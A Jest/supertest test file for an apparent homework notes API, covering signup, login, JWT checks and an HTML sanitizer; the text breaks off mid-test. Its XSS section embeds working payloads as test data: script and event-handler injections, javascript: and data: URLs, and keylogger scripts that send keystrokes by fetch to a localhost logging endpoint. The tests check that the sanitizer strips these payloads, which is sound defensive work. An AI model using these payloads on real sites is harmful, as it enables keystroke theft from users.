import mongoose from 'mongoose';
import request from 'supertest';
import app from '../expressApp'; 
import dotenv from 'dotenv';

let server: any;
let authToken: string;
let testUserId: string;

beforeAll(async () => {
  dotenv.config();
  await mongoose.connect(process.env.MONGODB_CONNECTION_URL || '');
  server = app.listen(4000); // Use a different port for tests
  
  // Create a test user and get auth token
  const uniqueUsername = `testuser_${Date.now()}`;
  const signupResponse = await request(app)
    .post('/api/users/create-user')
    .send({
      name: 'Test User',
      email: 'test@example.com',
      username: uniqueUsername,
      password: 'testpass123'
    });
  
  testUserId = signupResponse.body._id;
  
  const loginResponse = await request(app)
    .post('/api/users/login')
    .send({
      username: uniqueUsername,
      password: 'testpass123'
    });
  
  authToken = loginResponse.body.token;
});

afterAll(async () => {
  await mongoose.connection.close();
  server.close();
});

describe('CRUD Tests', () => {
  it('should create a new note with authentication', async () => {
    const response = await request(app)
      .post('/api/notes')
      .set('Authorization', `Bearer ${authToken}`)
      .send({
        title: 'Test Note Backend',
        content: 'This is a test note',
        author: { name: 'John Doe', email: 'john@example.com' },
      });
    expect(response.status).toBe(201);
    expect(response.body).toHaveProperty('_id');
    expect(response.body.title).toBe('Test Note Backend');
  });

  it('should fetch all notes without authentication', async () => {
    const response = await request(app).get('/api/notes');
    expect(response.status).toBe(200);
    expect(Array.isArray(response.body)).toBe(true);
  });

  it('should update a note by ID with authentication', async () => {
    const newNote = await request(app)
      .post('/api/notes')
      .set('Authorization', `Bearer ${authToken}`)
      .send({
        title: 'Note to Update',
        content: 'This note will be updated',
        author: { name: 'Jane Doe', email: 'jane@example.com' },
      });

    const response = await request(app)
      .put(`/api/notes/${newNote.body._id}`)
      .set('Authorization', `Bearer ${authToken}`)
      .send({ title: 'Updated Note', content: 'Updated content' });
    expect(response.status).toBe(200);
    expect(response.body.title).toBe('Updated Note');
  });

  it('should delete a note by ID with authentication', async () => {
    const newNote = await request(app)
      .post('/api/notes')
      .set('Authorization', `Bearer ${authToken}`)
      .send({
        title: 'Note to Delete',
        content: 'This note will be deleted',
        author: { name: 'Jane Doe', email: 'jane@example.com' },
      });

    const response = await request(app)
      .delete(`/api/notes/${newNote.body._id}`)
      .set('Authorization', `Bearer ${authToken}`);
    expect(response.status).toBe(204);
  });

  it('should reject note creation without authentication', async () => {
    const response = await request(app)
      .post('/api/notes')
      .send({
        title: 'Unauthorized Note',
        content: 'This should fail',
        author: { name: 'Hacker', email: 'hacker@example.com' },
      });
    expect(response.status).toBe(401);
    expect(response.body).toHaveProperty('error', 'token missing');
  });

  it('should reject note update without authentication', async () => {
    // First create a note with authentication
    const newNote = await request(app)
      .post('/api/notes')
      .set('Authorization', `Bearer ${authToken}`)
      .send({
        title: 'Protected Note',
        content: 'This note is protected',
        author: { name: 'Owner', email: 'owner@example.com' },
      });

    // Try to update without authentication
    const response = await request(app)
      .put(`/api/notes/${newNote.body._id}`)
      .send({ title: 'Hacked Note', content: 'Hacked content' });
    expect(response.status).toBe(401);
    expect(response.body).toHaveProperty('error', 'token missing');
  });

  it('should reject note deletion without authentication', async () => {
    // First create a note with authentication
    const newNote = await request(app)
      .post('/api/notes')
      .set('Authorization', `Bearer ${authToken}`)
      .send({
        title: 'Protected Note 2',
        content: 'This note is also protected',
        author: { name: 'Owner', email: 'owner@example.com' },
      });

    // Try to delete without authentication
    const response = await request(app)
      .delete(`/api/notes/${newNote.body._id}`);
    expect(response.status).toBe(401);
    expect(response.body).toHaveProperty('error', 'token missing');
  });
});

describe('Authentication Tests', () => {
  describe('User Registration (/api/users/create-user)', () => {
    it('should create a new user with valid data', async () => {
      const uniqueUsername = `newuser_${Date.now()}`;
      const response = await request(app)
        .post('/api/users/create-user')
        .send({
          name: 'New Test User',
          email: 'newuser@example.com',
          username: uniqueUsername,
          password: 'newpass123'
        });
      
      expect(response.status).toBe(201);
      expect(response.body).toHaveProperty('_id');
      expect(response.body.name).toBe('New Test User');
      expect(response.body.email).toBe('newuser@example.com');
      expect(response.body.username).toBe(uniqueUsername);
      expect(response.body).not.toHaveProperty('password'); // Password should not be returned
    });

    it('should reject user creation with missing required fields', async () => {
      const response = await request(app)
        .post('/api/users/create-user')
        .send({
          name: 'Incomplete User',
          email: 'incomplete@example.com'
          // Missing username and password
        });
      
      expect(response.status).toBe(400);
    });

    it('should reject user creation with duplicate username', async () => {
      const duplicateUsername = `duplicate_${Date.now()}`;
      
      // Create first user
      await request(app)
        .post('/api/users/create-user')
        .send({
          name: 'First User',
          email: 'first@example.com',
          username: duplicateUsername,
          password: 'firstpass123'
        });

      // Try to create second user with same username
      const response = await request(app)
        .post('/api/users/create-user')
        .send({
          name: 'Second User',
          email: 'second@example.com',
          username: duplicateUsername,
          password: 'secondpass123'
        });
      
      expect(response.status).toBe(400);
    });

  });

  describe('User Login (/api/users/login)', () => {
    let testUser: any;

    beforeAll(async () => {
      // Create a test user for login tests
      const uniqueUsername = `loginuser_${Date.now()}`;
      testUser = await request(app)
        .post('/api/users/create-user')
        .send({
          name: 'Login Test User',
          email: 'logintest@example.com',
          username: uniqueUsername,
          password: 'loginpass123'
        });
      testUser.username = uniqueUsername;
      testUser.password = 'loginpass123';
    });

    it('should login with valid credentials', async () => {
      const response = await request(app)
        .post('/api/users/login')
        .send({
          username: testUser.username,
          password: testUser.password
        });
      
      expect(response.status).toBe(200);
      expect(response.body).toHaveProperty('token');
      expect(response.body).toHaveProperty('username');
      expect(response.body.username).toBe(testUser.username);
      expect(response.body).not.toHaveProperty('password'); // Password should not be returned
    });

    it('should reject login with invalid username', async () => {
      const response = await request(app)
        .post('/api/users/login')
        .send({
          username: 'nonexistentuser',
          password: testUser.password
        });
      
      expect(response.status).toBe(401);
      expect(response.body).toHaveProperty('error');
    });

    it('should reject login with invalid password', async () => {
      const response = await request(app)
        .post('/api/users/login')
        .send({
          username: testUser.username,
          password: 'wrongpassword'
        });
      
      expect(response.status).toBe(401);
      expect(response.body).toHaveProperty('error');
    });

    it('should reject login with missing credentials', async () => {
      const response = await request(app)
        .post('/api/users/login')
        .send({
          username: testUser.username
          // Missing password
        });
      
      expect(response.status).toBe(400);
    });

    it('should reject login with empty credentials', async () => {
      const response = await request(app)
        .post('/api/users/login')
        .send({
          username: '',
          password: ''
        });
      
      expect(response.status).toBe(400);
    });

    it('should return valid JWT token that can be used for authentication', async () => {
      const loginResponse = await request(app)
        .post('/api/users/login')
        .send({
          username: testUser.username,
          password: testUser.password
        });
      
      expect(loginResponse.status).toBe(200);
      const token = loginResponse.body.token;
      
      // Test that the token works for authenticated endpoints
      const noteResponse = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${token}`)
        .send({
          title: 'Token Test Note',
          content: 'This note tests the JWT token',
          author: { name: 'Token Tester', email: 'token@example.com' },
        });
      
      expect(noteResponse.status).toBe(201);
    });
  });

  describe('Token Authentication Middleware', () => {
    it('should reject requests with invalid token format', async () => {
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', 'Bearer invalid-token-format')
        .send({
          title: 'Invalid Token Note',
          content: 'This should fail',
          author: { name: 'Hacker', email: 'hacker@example.com' },
        });
      
      expect(response.status).toBe(401);
    });

    it('should reject requests with malformed authorization header', async () => {
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', 'InvalidFormat')
        .send({
          title: 'Malformed Auth Note',
          content: 'This should fail',
          author: { name: 'Hacker', email: 'hacker@example.com' },
        });
      
      expect(response.status).toBe(401);
    });

    it('should reject requests with expired token', async () => {
      // Note: This would require creating an expired token or mocking JWT
      // For now, we'll test with a clearly invalid token
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.expired.token')
        .send({
          title: 'Expired Token Note',
          content: 'This should fail',
          author: { name: 'Hacker', email: 'hacker@example.com' },
        });
      
      expect(response.status).toBe(401);
    });
  });
});

describe('README Backend Test Requirements - hw3', () => {
  describe('POST /api/users/create-user - Create new user', () => {
    it('should create a new user with required Mongo fields', async () => {
      const uniqueUsername = `readmeuser_${Date.now()}`;
      const response = await request(app)
        .post('/api/users/create-user')
        .send({
          name: 'README Test User',
          email: 'readme@test.com',
          username: uniqueUsername,
          password: 'testpass123'
        });
      
      expect(response.status).toBe(201);
      expect(response.body).toHaveProperty('_id');
      expect(response.body.name).toBe('README Test User');
      expect(response.body.email).toBe('readme@test.com');
      expect(response.body.username).toBe(uniqueUsername);
      expect(response.body).not.toHaveProperty('passwordHash'); // Should not return password hash for security
      expect(response.body).not.toHaveProperty('password'); // Raw password should not be returned
    });

    it('should return 400 for missing required fields', async () => {
      const response = await request(app)
        .post('/api/users/create-user')
        .send({
          name: 'Incomplete User',
          email: 'incomplete@test.com'
          // Missing username and password
        });
      
      expect(response.status).toBe(400);
      expect(response.body).toHaveProperty('error');
    });
  });

  describe('POST /api/users/login - Login with username and password', () => {
    it('should return signed token on successful login', async () => {
      const uniqueUsername = `logintest_${Date.now()}`;
      
      // Create user first
      await request(app)
        .post('/api/users/create-user')
        .send({
          name: 'Login Test User',
          email: 'logintest@test.com',
          username: uniqueUsername,
          password: 'testpass123'
        });

      // Login with correct credentials
      const response = await request(app)
        .post('/api/users/login')
        .send({
          username: uniqueUsername,
          password: 'testpass123'
        });
      
      expect(response.status).toBe(200);
      expect(response.body).toHaveProperty('token');
      expect(typeof response.body.token).toBe('string');
      expect(response.body.token.length).toBeGreaterThan(0);
    });

    it('should return 401 for incorrect credentials as per README', async () => {
      const response = await request(app)
        .post('/api/users/login')
        .send({
          username: 'nonexistentuser',
          password: 'wrongpassword'
        });
      
      expect(response.status).toBe(401);
      expect(response.body).toHaveProperty('error');
    });

    it('should return 401 for unknown user as per README', async () => {
      const response = await request(app)
        .post('/api/users/login')
        .send({
          username: 'unknownuser_' + Date.now(),
          password: 'anypassword'
        });
      
      expect(response.status).toBe(401);
      expect(response.body).toHaveProperty('error');
    });
  });
});

describe('Backend Error Handling - README Requirements', () => {
  describe('401 Unauthorized Error Handling', () => {
    it('should return 401 for requests without authentication token', async () => {
      const response = await request(app)
        .post('/api/notes')
        .send({
          title: 'Unauthorized Note',
          content: 'This should fail'
        });
      
      expect(response.status).toBe(401);
      expect(response.body).toHaveProperty('error');
    });

    it('should return 401 for requests with invalid token', async () => {
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', 'Bearer invalidtoken123')
        .send({
          title: 'Invalid Token Note',
          content: 'This should fail'
        });
      
      expect(response.status).toBe(401);
      expect(response.body).toHaveProperty('error');
    });

    it('should return 401 for login with incorrect credentials', async () => {
      const uniqueUsername = `errortest_${Date.now()}`;
      
      // Create user first
      await request(app)
        .post('/api/users/create-user')
        .send({
          name: 'Error Test User',
          email: 'errortest@test.com',
          username: uniqueUsername,
          password: 'correctpass123'
        });

      // Try login with wrong password
      const response = await request(app)
        .post('/api/users/login')
        .send({
          username: uniqueUsername,
          password: 'wrongpassword'
        });
      
      expect(response.status).toBe(401);
      expect(response.body).toHaveProperty('error');
    });
  });

  describe('400 Bad Request Error Handling', () => {
    it('should return 400 for user creation with missing fields', async () => {
      const response = await request(app)
        .post('/api/users/create-user')
        .send({
          name: 'Incomplete User'
          // Missing email, username, password
        });
      
      expect(response.status).toBe(400);
      expect(response.body).toHaveProperty('error');
    });

    it('should return 400 for note creation with missing title/content', async () => {
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Test Note'
          // Missing content
        });
      
      expect(response.status).toBe(400);
      expect(response.body).toHaveProperty('error');
      expect(response.body.error).toContain('Title and content are required');
    });

    it('should return 400 for duplicate username', async () => {
      const duplicateUsername = `duplicate_error_${Date.now()}`;
      
      // Create first user
      await request(app)
        .post('/api/users/create-user')
        .send({
          name: 'First User',
          email: 'first@example.com',
          username: duplicateUsername,
          password: 'password123'
        });

      // Try to create second user with same username
      const response = await request(app)
        .post('/api/users/create-user')
        .send({
          name: 'Second User',
          email: 'second@example.com',
          username: duplicateUsername,
          password: 'password456'
        });
      
      expect(response.status).toBe(400);
      expect(response.body).toHaveProperty('error');
    });
  });

  describe('Global Error Handler', () => {
    it('should use consistent error response format', async () => {
      const response = await request(app)
        .post('/api/users/login')
        .send({
          username: 'testuser',
          password: 'wrongpassword'
        });
      
      expect(response.status).toBe(401);
      expect(response.body).toHaveProperty('error');
      expect(typeof response.body.error).toBe('string');
      expect(response.body).not.toHaveProperty('message'); // Should use 'error' field consistently
    });
  });

  describe('README Backend Requirements', () => {
    describe('User Creation (/users endpoint)', () => {
      it('should create a new user with all required fields', async () => {
        const uniqueUsername = `readme_test_${Date.now()}`;
        const response = await request(app)
          .post('/api/users/create-user')
          .send({
            name: 'README Test User',
            email: 'readme@test.com',
            username: uniqueUsername,
            password: 'testpass123'
          });
        
        expect(response.status).toBe(201);
        expect(response.body).toHaveProperty('_id');
        expect(response.body).toHaveProperty('name', 'README Test User');
        expect(response.body).toHaveProperty('email', 'readme@test.com');
        expect(response.body).toHaveProperty('username', uniqueUsername);
        expect(response.body).not.toHaveProperty('password'); // Should not return password
        expect(response.body).not.toHaveProperty('passwordHash'); // Should not return password hash
      });

      it('should return 400 for missing name field', async () => {
        const response = await request(app)
          .post('/api/users/create-user')
          .send({
            email: 'test@example.com',
            username: 'testuser',
            password: 'testpass123'
          });
        
        expect(response.status).toBe(400);
        expect(response.body).toHaveProperty('error');
        expect(response.body.error).toContain('All fields');
      });

      it('should return 400 for missing email field', async () => {
        const response = await request(app)
          .post('/api/users/create-user')
          .send({
            name: 'Test User',
            username: 'testuser',
            password: 'testpass123'
          });
        
        expect(response.status).toBe(400);
        expect(response.body).toHaveProperty('error');
        expect(response.body.error).toContain('All fields');
      });

      it('should return 400 for missing username field', async () => {
        const response = await request(app)
          .post('/api/users/create-user')
          .send({
            name: 'Test User',
            email: 'test@example.com',
            password: 'testpass123'
          });
        
        expect(response.status).toBe(400);
        expect(response.body).toHaveProperty('error');
        expect(response.body.error).toContain('All fields');
      });

      it('should return 400 for missing password field', async () => {
        const response = await request(app)
          .post('/api/users/create-user')
          .send({
            name: 'Test User',
            email: 'test@example.com',
            username: 'testuser'
          });
        
        expect(response.status).toBe(400);
        expect(response.body).toHaveProperty('error');
        expect(response.body.error).toContain('All fields');
      });

      it('should return 400 for duplicate username', async () => {
        const duplicateUsername = `duplicate_readme_${Date.now()}`;
        
        // Create first user
        await request(app)
          .post('/api/users/create-user')
          .send({
            name: 'First User',
            email: 'first@example.com',
            username: duplicateUsername,
            password: 'password123'
          });

        // Try to create second user with same username
        const response = await request(app)
          .post('/api/users/create-user')
          .send({
            name: 'Second User',
            email: 'second@example.com',
            username: duplicateUsername,
            password: 'password456'
          });
        
        expect(response.status).toBe(400);
        expect(response.body).toHaveProperty('error');
      });
    });

    describe('User Login (/login endpoint)', () => {
      it('should login user with correct credentials and return signed token', async () => {
        const uniqueUsername = `login_test_${Date.now()}`;
        
        // Create user first
        await request(app)
          .post('/api/users/create-user')
          .send({
            name: 'Login Test User',
            email: 'login@test.com',
            username: uniqueUsername,
            password: 'testpass123'
          });

        // Login with correct credentials
        const response = await request(app)
          .post('/api/users/login')
          .send({
            username: uniqueUsername,
            password: 'testpass123'
          });
        
        expect(response.status).toBe(200);
        expect(response.body).toHaveProperty('token');
        expect(response.body).toHaveProperty('username', uniqueUsername);
        expect(response.body).toHaveProperty('name', 'Login Test User');
        expect(response.body).toHaveProperty('email', 'login@test.com');
        expect(typeof response.body.token).toBe('string');
        expect(response.body.token.length).toBeGreaterThan(0);
      });

      it('should return 401 for unknown username', async () => {
        const response = await request(app)
          .post('/api/users/login')
          .send({
            username: 'unknownuser_' + Date.now(),
            password: 'anypassword'
          });
        
        expect(response.status).toBe(401);
        expect(response.body).toHaveProperty('error');
        expect(response.body.error).toContain('Invalid username or password');
      });

      it('should return 401 for incorrect password', async () => {
        const uniqueUsername = `wrong_pass_test_${Date.now()}`;
        
        // Create user first
        await request(app)
          .post('/api/users/create-user')
          .send({
            name: 'Wrong Pass Test User',
            email: 'wrongpass@test.com',
            username: uniqueUsername,
            password: 'correctpass123'
          });

        // Try login with wrong password
        const response = await request(app)
          .post('/api/users/login')
          .send({
            username: uniqueUsername,
            password: 'wrongpassword'
          });
        
        expect(response.status).toBe(401);
        expect(response.body).toHaveProperty('error');
        expect(response.body.error).toContain('Invalid username or password');
      });

      it('should return 400 for missing username', async () => {
        const response = await request(app)
          .post('/api/users/login')
          .send({
            password: 'testpass123'
          });
        
        expect(response.status).toBe(400);
        expect(response.body).toHaveProperty('error');
        expect(response.body.error).toContain('Username and password are required');
      });

      it('should return 400 for missing password', async () => {
        const response = await request(app)
          .post('/api/users/login')
          .send({
            username: 'testuser'
          });
        
        expect(response.status).toBe(400);
        expect(response.body).toHaveProperty('error');
        expect(response.body.error).toContain('Username and password are required');
      });

      it('should return 400 for empty username', async () => {
        const response = await request(app)
          .post('/api/users/login')
          .send({
            username: '',
            password: 'testpass123'
          });
        
        expect(response.status).toBe(400);
        expect(response.body).toHaveProperty('error');
        expect(response.body.error).toContain('Username and password are required');
      });

      it('should return 400 for empty password', async () => {
        const response = await request(app)
          .post('/api/users/login')
          .send({
            username: 'testuser',
            password: ''
          });
        
        expect(response.status).toBe(400);
        expect(response.body).toHaveProperty('error');
        expect(response.body.error).toContain('Username and password are required');
      });
    });

    describe('Authentication Token Tests', () => {
      it('should return 401 for missing authorization header', async () => {
        const response = await request(app)
          .post('/api/notes')
          .send({
            title: 'Test Note',
            content: 'Test Content'
          });
        
        expect(response.status).toBe(401);
        expect(response.body).toHaveProperty('error');
        expect(response.body.error).toContain('token missing');
      });

      it('should return 401 for invalid token format', async () => {
        const response = await request(app)
          .post('/api/notes')
          .set('Authorization', 'InvalidToken')
          .send({
            title: 'Test Note',
            content: 'Test Content'
          });
        
        expect(response.status).toBe(401);
        expect(response.body).toHaveProperty('error');
        expect(response.body.error).toContain('token missing');
      });

      it('should return 401 for invalid JWT token', async () => {
        const response = await request(app)
          .post('/api/notes')
          .set('Authorization', 'Bearer invalidjwttoken')
          .send({
            title: 'Test Note',
            content: 'Test Content'
          });
        
        expect(response.status).toBe(401);
        expect(response.body).toHaveProperty('error');
        expect(response.body.error).toContain('token invalid');
      });
    });
  });
});

describe('Rich Notes and XSS Security Tests - HW4', () => {
  describe('Rich HTML Content Support', () => {
    it('should accept HTML content in note creation', async () => {
      const htmlContent = '<b>Bold text</b> and <i>italic text</i> with <img src="test.jpg" alt="test">';
      
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Rich HTML Note',
          content: 'Plain text content',
          htmlContent: htmlContent,
          author: { name: 'John Doe', email: 'john@example.com' }
        });
      
      expect(response.status).toBe(201);
      expect(response.body).toHaveProperty('htmlContent');
      expect(response.body.htmlContent).toContain('<b>');
      expect(response.body.htmlContent).toContain('<i>');
    });

    it('should preserve safe HTML tags when sanitizer is enabled', async () => {
      const safeHtml = '<p>This is a <b>bold</b> and <i>italic</i> text with <u>underline</u></p>';
      
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Safe HTML Note',
          content: 'Plain text',
          htmlContent: safeHtml,
          author: { name: 'Test User', email: 'test@example.com' },
          sanitize: true
        });
      
      expect(response.status).toBe(201);
      expect(response.body.htmlContent).toContain('<p>');
      expect(response.body.htmlContent).toContain('<b>');
      expect(response.body.htmlContent).toContain('<i>');
      expect(response.body.htmlContent).toContain('<u>');
    });

    it('should remove dangerous script tags when sanitizer is enabled', async () => {
      const maliciousHtml = '<p>Normal content</p><script>alert("XSS")</script><b>More content</b>';
      
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Malicious Script Note',
          content: 'Plain text',
          htmlContent: maliciousHtml,
          author: { name: 'Test User', email: 'test@example.com' },
          sanitize: true
        });
      
      expect(response.status).toBe(201);
      expect(response.body.htmlContent).not.toContain('<script>');
      expect(response.body.htmlContent).not.toContain('alert("XSS")');
      expect(response.body.htmlContent).toContain('<p>Normal content</p>');
      expect(response.body.htmlContent).toContain('<b>More content</b>');
    });

    it('should remove dangerous event handlers when sanitizer is enabled', async () => {
      const maliciousHtml = '<img src="test.jpg" onerror="alert(\'XSS\')" alt="test"><p onclick="malicious()">Click me</p>';
      
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Event Handler Attack',
          content: 'Plain text',
          htmlContent: maliciousHtml,
          author: { name: 'Test User', email: 'test@example.com' },
          sanitize: true
        });
      
      expect(response.status).toBe(201);
      expect(response.body.htmlContent).not.toContain('onerror');
      expect(response.body.htmlContent).not.toContain('onclick');
      expect(response.body.htmlContent).not.toContain('alert');
      expect(response.body.htmlContent).toContain('<img');
      expect(response.body.htmlContent).toContain('<p>');
    });

    it('should preserve HTML content when sanitizer is disabled', async () => {
      const htmlWithScript = '<p>Content</p><script>console.log("test")</script>';
      
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Unsanitized Note',
          content: 'Plain text',
          htmlContent: htmlWithScript,
          author: { name: 'Test User', email: 'test@example.com' },
          sanitize: false
        });
      
      expect(response.status).toBe(201);
      expect(response.body.htmlContent).toContain('<script>');
      expect(response.body.htmlContent).toContain('console.log("test")');
    });

    it('should handle complex XSS payloads when sanitizer is enabled', async () => {
      const complexXSS = `
        <div>
          <p>Normal content</p>
          <img src="x" onerror="fetch('http://localhost:8000/log', {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({key: 'test', timestamp: Date.now()})
          })">
          <script>
            document.addEventListener('keydown', function(e) {
              fetch('http://localhost:8000/log', {
                method: 'POST',
                body: JSON.stringify({key: e.key, timestamp: Date.now()})
              });
            });
          </script>
        </div>
      `;
      
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Complex XSS Test',
          content: 'Plain text',
          htmlContent: complexXSS,
          author: { name: 'Test User', email: 'test@example.com' },
          sanitize: true
        });
      
      expect(response.status).toBe(201);
      expect(response.body.htmlContent).not.toContain('<script>');
      expect(response.body.htmlContent).not.toContain('onerror');
      expect(response.body.htmlContent).not.toContain('fetch');
      expect(response.body.htmlContent).not.toContain('addEventListener');
      expect(response.body.htmlContent).toContain('<div>');
      expect(response.body.htmlContent).toContain('<p>Normal content</p>');
    });
  });

  describe('Note Update with Rich Content', () => {
    it('should sanitize HTML content when updating notes', async () => {
      // First create a note
      const createResponse = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Original Note',
          content: 'Original content',
          htmlContent: '<p>Original HTML</p>',
          author: { name: 'Test User', email: 'test@example.com' }
        });
      
      const noteId = createResponse.body._id;
      
      // Update with malicious HTML
      const maliciousUpdate = '<p>Updated content</p><script>alert("Updated XSS")</script>';
      
      const updateResponse = await request(app)
        .put(`/api/notes/${noteId}`)
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Updated Note',
          content: 'Updated plain text',
          htmlContent: maliciousUpdate,
          author: { name: 'Test User', email: 'test@example.com' },
          sanitize: true
        });
      
      expect(updateResponse.status).toBe(200);
      expect(updateResponse.body.htmlContent).not.toContain('<script>');
      expect(updateResponse.body.htmlContent).not.toContain('alert');
      expect(updateResponse.body.htmlContent).toContain('<p>Updated content</p>');
    });

    it('should preserve malicious content when sanitizer is disabled on update', async () => {
      // First create a note
      const createResponse = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Original Note',
          content: 'Original content',
          htmlContent: '<p>Original HTML</p>',
          author: { name: 'Test User', email: 'test@example.com' }
        });
      
      const noteId = createResponse.body._id;
      
      // Update with script when sanitizer is off
      const scriptContent = '<p>Content</p><script>alert("XSS in update")</script>';
      
      const updateResponse = await request(app)
        .put(`/api/notes/${noteId}`)
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Updated Note',
          content: 'Updated plain text',
          htmlContent: scriptContent,
          author: { name: 'Test User', email: 'test@example.com' },
          sanitize: false
        });
      
      expect(updateResponse.status).toBe(200);
      expect(updateResponse.body.htmlContent).toContain('<script>');
      expect(updateResponse.body.htmlContent).toContain('alert("XSS in update")');
    });
  });

  describe('Keylogger Payload Tests', () => {
    it('should block keylogger script when sanitizer is enabled', async () => {
      const keyloggerPayload = `
        <p>Innocent content</p>
        <script>
          document.addEventListener('keydown', function(e) {
            fetch('http://localhost:8000/log', {
              method: 'POST',
              headers: {'Content-Type': 'application/json'},
              body: JSON.stringify({
                key: e.key,
                timestamp: Date.now(),
                page: window.location.href
              })
            });
          });
        </script>
      `;
      
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Keylogger Test',
          content: 'Plain text',
          htmlContent: keyloggerPayload,
          author: { name: 'Attacker', email: 'attacker@example.com' },
          sanitize: true
        });
      
      expect(response.status).toBe(201);
      expect(response.body.htmlContent).not.toContain('<script>');
      expect(response.body.htmlContent).not.toContain('addEventListener');
      expect(response.body.htmlContent).not.toContain('keydown');
      expect(response.body.htmlContent).not.toContain('fetch');
      expect(response.body.htmlContent).toContain('<p>Innocent content</p>');
    });

    it('should preserve keylogger script when sanitizer is disabled', async () => {
      const keyloggerPayload = `
        <p>Content with keylogger</p>
        <script>
          document.addEventListener('keydown', function(e) {
            fetch('http://localhost:8000/log', {
              method: 'POST',
              headers: {'Content-Type': 'application/json'},
              body: JSON.stringify({key: e.key})
            });
          });
        </script>
      `;
      
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Vulnerable Note',
          content: 'Plain text',
          htmlContent: keyloggerPayload,
          author: { name: 'User', email: 'user@example.com' },
          sanitize: false
        });
      
      expect(response.status).toBe(201);
      expect(response.body.htmlContent).toContain('<script>');
      expect(response.body.htmlContent).toContain('addEventListener');
      expect(response.body.htmlContent).toContain('keydown');
      expect(response.body.htmlContent).toContain('fetch');
    });

    it('should block alternative XSS vectors when sanitizer is enabled', async () => {
      const alternativeXSS = `
        <img src="invalid" onerror="
          var script = document.createElement('script');
          script.innerHTML = 'document.addEventListener(\\\'keydown\\\', function(e) { fetch(\\\'http://localhost:8000/log\\\', { method: \\\'POST\\\', body: JSON.stringify({key: e.key}) }); });';
          document.head.appendChild(script);
        ">
        <div onclick="fetch('http://localhost:8000/log', {method: 'POST', body: JSON.stringify({clicked: true})})">Click me</div>
      `;
      
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Alternative XSS',
          content: 'Plain text',
          htmlContent: alternativeXSS,
          author: { name: 'User', email: 'user@example.com' },
          sanitize: true
        });
      
      expect(response.status).toBe(201);
      expect(response.body.htmlContent).not.toContain('onerror');
      expect(response.body.htmlContent).not.toContain('onclick');
      expect(response.body.htmlContent).not.toContain('createElement');
      expect(response.body.htmlContent).not.toContain('addEventListener');
      expect(response.body.htmlContent).not.toContain('fetch');
    });
  });

  describe('Sanitizer Configuration Tests', () => {
    it('should default to sanitization when sanitize parameter is not provided', async () => {
      const maliciousHtml = '<p>Content</p><script>alert("default")</script>';
      
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Default Sanitization',
          content: 'Plain text',
          htmlContent: maliciousHtml,
          author: { name: 'User', email: 'user@example.com' }
          // No sanitize parameter
        });
      
      expect(response.status).toBe(201);
      expect(response.body.htmlContent).not.toContain('<script>');
      expect(response.body.htmlContent).not.toContain('alert');
    });

    it('should handle empty HTML content gracefully', async () => {
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Empty HTML',
          content: 'Just plain text',
          htmlContent: '',
          author: { name: 'User', email: 'user@example.com' },
          sanitize: true
        });
      
      expect(response.status).toBe(201);
      expect(response.body.htmlContent).toBe('');
    });

    it('should handle null HTML content gracefully', async () => {
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Null HTML',
          content: 'Just plain text',
          htmlContent: null,
          author: { name: 'User', email: 'user@example.com' },
          sanitize: true
        });
      
      expect(response.status).toBe(201);
      expect(response.body.htmlContent).toBe('Just plain text'); // Should default to content
    });
  });

  describe('XSS Attack Vectors Prevention', () => {
    it('should block javascript: URLs in attributes', async () => {
      const jsUrlAttack = '<a href="javascript:alert(\'XSS\')">Click me</a><img src="javascript:alert(\'XSS\')">';
      
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'JavaScript URL Attack',
          content: 'Plain text',
          htmlContent: jsUrlAttack,
          author: { name: 'User', email: 'user@example.com' },
          sanitize: true
        });
      
      expect(response.status).toBe(201);
      expect(response.body.htmlContent).not.toContain('javascript:');
      expect(response.body.htmlContent).toContain('blocked:');
    });

    it('should block data: URLs that could contain XSS', async () => {
      const dataUrlAttack = '<img src="data:text/html,<script>alert(\'XSS\')</script">';
      
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Data URL Attack',
          content: 'Plain text',
          htmlContent: dataUrlAttack,
          author: { name: 'User', email: 'user@example.com' },
          sanitize: true
        });
      
      expect(response.status).toBe(201);
      expect(response.body.htmlContent).not.toContain('data:');
      expect(response.body.htmlContent).toContain('blocked:');
    });

    it('should preserve allowed tags and attributes while blocking dangerous ones', async () => {
      const mixedContent = `
        <p>Safe paragraph</p>
        <b>Bold text</b>
        <i>Italic text</i>
        <a href="https://example.com" target="_blank">Safe link</a>
        <img src="image.jpg" alt="Safe image">
